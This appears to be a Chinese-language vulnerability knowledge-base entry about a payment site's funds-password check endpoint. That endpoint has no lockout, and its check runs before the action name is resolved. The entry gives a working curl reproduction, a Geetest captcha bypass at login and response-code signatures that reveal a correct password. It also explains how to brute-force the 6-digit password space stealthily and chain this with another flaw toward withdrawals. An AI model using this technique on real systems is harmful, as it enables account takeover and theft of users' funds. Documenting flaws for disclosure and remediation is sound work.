# /wps/relay/passwordCheck/{action} 资金密码校验层：无错误次数限制 + 校验先于动作解析

> 同族互补（不是重复）：
> - kb#820：`/wps/v2/transaction/withdraw` 的 `password` 字段真假分叉 oracle（22 次错密码零锁定），**校验点绑在提现写接口上**；
> - 本条：`/wps/relay/passwordCheck/{action}` 是**独立的通用校验层**，且**校验发生在动作名解析之前**，
>   因此可以用一个不存在的动作名单独当"资金密码在线校验器"用，不触碰任何业务动作。
> 两者可互相印证"该站资金密码无锁定"，但端点、依赖与用法不同。

## 一句话
`POST /wps/relay/passwordCheck/MCSFE_redeemPointReward` 对资金密码的错误尝试**无锁定、无递增延迟、无验证码**；
并且在**解析目标动作名之前**就完成校验（假名动作 `getPlayerRankProgressZZZ9q7` 同样返回 `#103`/`#543`），
可被当作稳定的资金密码在线校验点：连续 28 次错误密码后，第 29 次正确密码仍正常通过到下一层。

## 前置条件
1) 一个有效会员会话（本次为现场自建账号，非他人）：
   - `GET /wps/session/key/rsa?t=<毫秒>`（零凭据）→ 256 hex 当轮 RSA 模数
   - `POST /wps/session/login`，信封内明文 `{"username":"<账号>","password":"<口令>","geetestChallenge":"abc","geetestSeccode":"def|jordan"}`
     （**不带** `geetestValidateV4`，两个 geetest 字段只要非空）→ 200，取 `value.token`（**裸 token，不加 Bearer**）
2) 站点自身 `encrypt.js` 的 `{RSA,DES}` 信封器：生成 `Encryption` 头 + `X-RSA` 头，body 为 `{"value":"<DES 密文>"}`
3) 固定头：`Merchant: <merchant>` / `Device: web` / `Language: CN` / `Authorization: <裸token>`
4) 单线程、间隔 ≥1.35s

## 复现
```bash
H=https://<target>; TOK='<裸token>'; MER='<merchant>'
req(){ curl -sS -D hdr.txt -o body.bin -w '[%{http_code} %{size_download}B] ' \
  --noproxy '*' -4 -k -X POST "$H/wps/relay/passwordCheck/$1" \
  -H "Merchant: $MER" -H 'Device: web' -H 'Language: CN' \
  -H "Authorization: $TOK" -H "Encryption: $ENC" -H "X-RSA: $MOD" \
  -H 'Content-Type: application/json' --data-binary @env.body; cat hdr.txt | grep -i x-error-code; }

# 1) 错误资金密码（应为 #103）
req MCSFE_redeemPointReward          # 明文体 {"password":"000000"} → 400/106B invalid.payment.pw
# 2) 正确资金密码（应越过密码层，落到动作前置分支 #543）
req MCSFE_redeemPointReward          # 明文体 {"password":"<正确值>"}  → 400/128B function.not.available
# 3) 假名动作对照（关键：证明校验先于动作存在性检查）
req getPlayerRankProgressZZZ9q7      # 错密码 → 400/106B #103；正确密码 → 400/128B #543
```

## 三态判据（长度+错误码，别只看状态码）
| 响应 | 含义 |
|---|---|
| 400 / 106B / `x-error-code: invalid.payment.pw`（`#103`） | 密码层真实执行、比对失败 |
| 400 / 128B / `x-error-code: function.not.available`（`#543`） | **密码层已通过**，停在动作层 |
| 401 / `#38` 类 | 会话门未过（token 缺失/加了 Bearer/过期） |

## 无限制的判定方法
- 连发 N 次错密码（本次累计 28 次：`000000` / `999999` 交替），逐发记录：
  - 响应恒为 400 / **106B** / `invalid.payment.pw`
  - 端到端耗时稳定 1.92–2.29s（**无递增阶梯**）
  - 无 `locked` / `too.many.attempts` / 验证码插入 / HTTP 429
- 第 29 发用正确密码 → 仍越过密码层到 `#543` ⇒ **账号与校验通道未被冻结**。

## 失败 / 易误判
- 把 `#103` 的 400 当成"接口不可用" → 它正是密码层在工作（`#200 empty.password` 105B 才是漏参）。
- `Authorization` 加了 `Bearer ` → 会话门 401。
- 模数过期（会轮换）→ 每次现取 `/wps/session/key/rsa`。
- 假名动作返回的 `#543` 与真实动作同构 → 说明校验层在前；若假名动作回 404/`function.not.exist` 而真实动作回 `#543`，则该站**没有**这个门序缺陷，本条不成立。
- 别套到实现不同的站点上：cashV3 族失败计数敏感（见 kb#525），一旦出现任何计数/锁定迹象立即停手。

## 影响
- 资金密码是本站提现、绑卡、钱包划转、积分兑换等写族的统一前置闸（`bindConfig.validatePaymentPassword=true`）。
  本校验层无限制 ⇒ 6 位纯数字空间（10^6）可在线枚举，且**不产生任何业务动作**（比在提现接口上爆破更隐蔽）。
- 与 kb#820（`bankCardId=0` 穿透参数层）叠加 = 密码确认后仅剩余额门槛。

## 合规边界
只对本条**现场自建的自有账号**做密码验证；不针对他人账号，不产生资金变动（全部停在 `#543` 之前）；入库已脱敏密码明文与 token。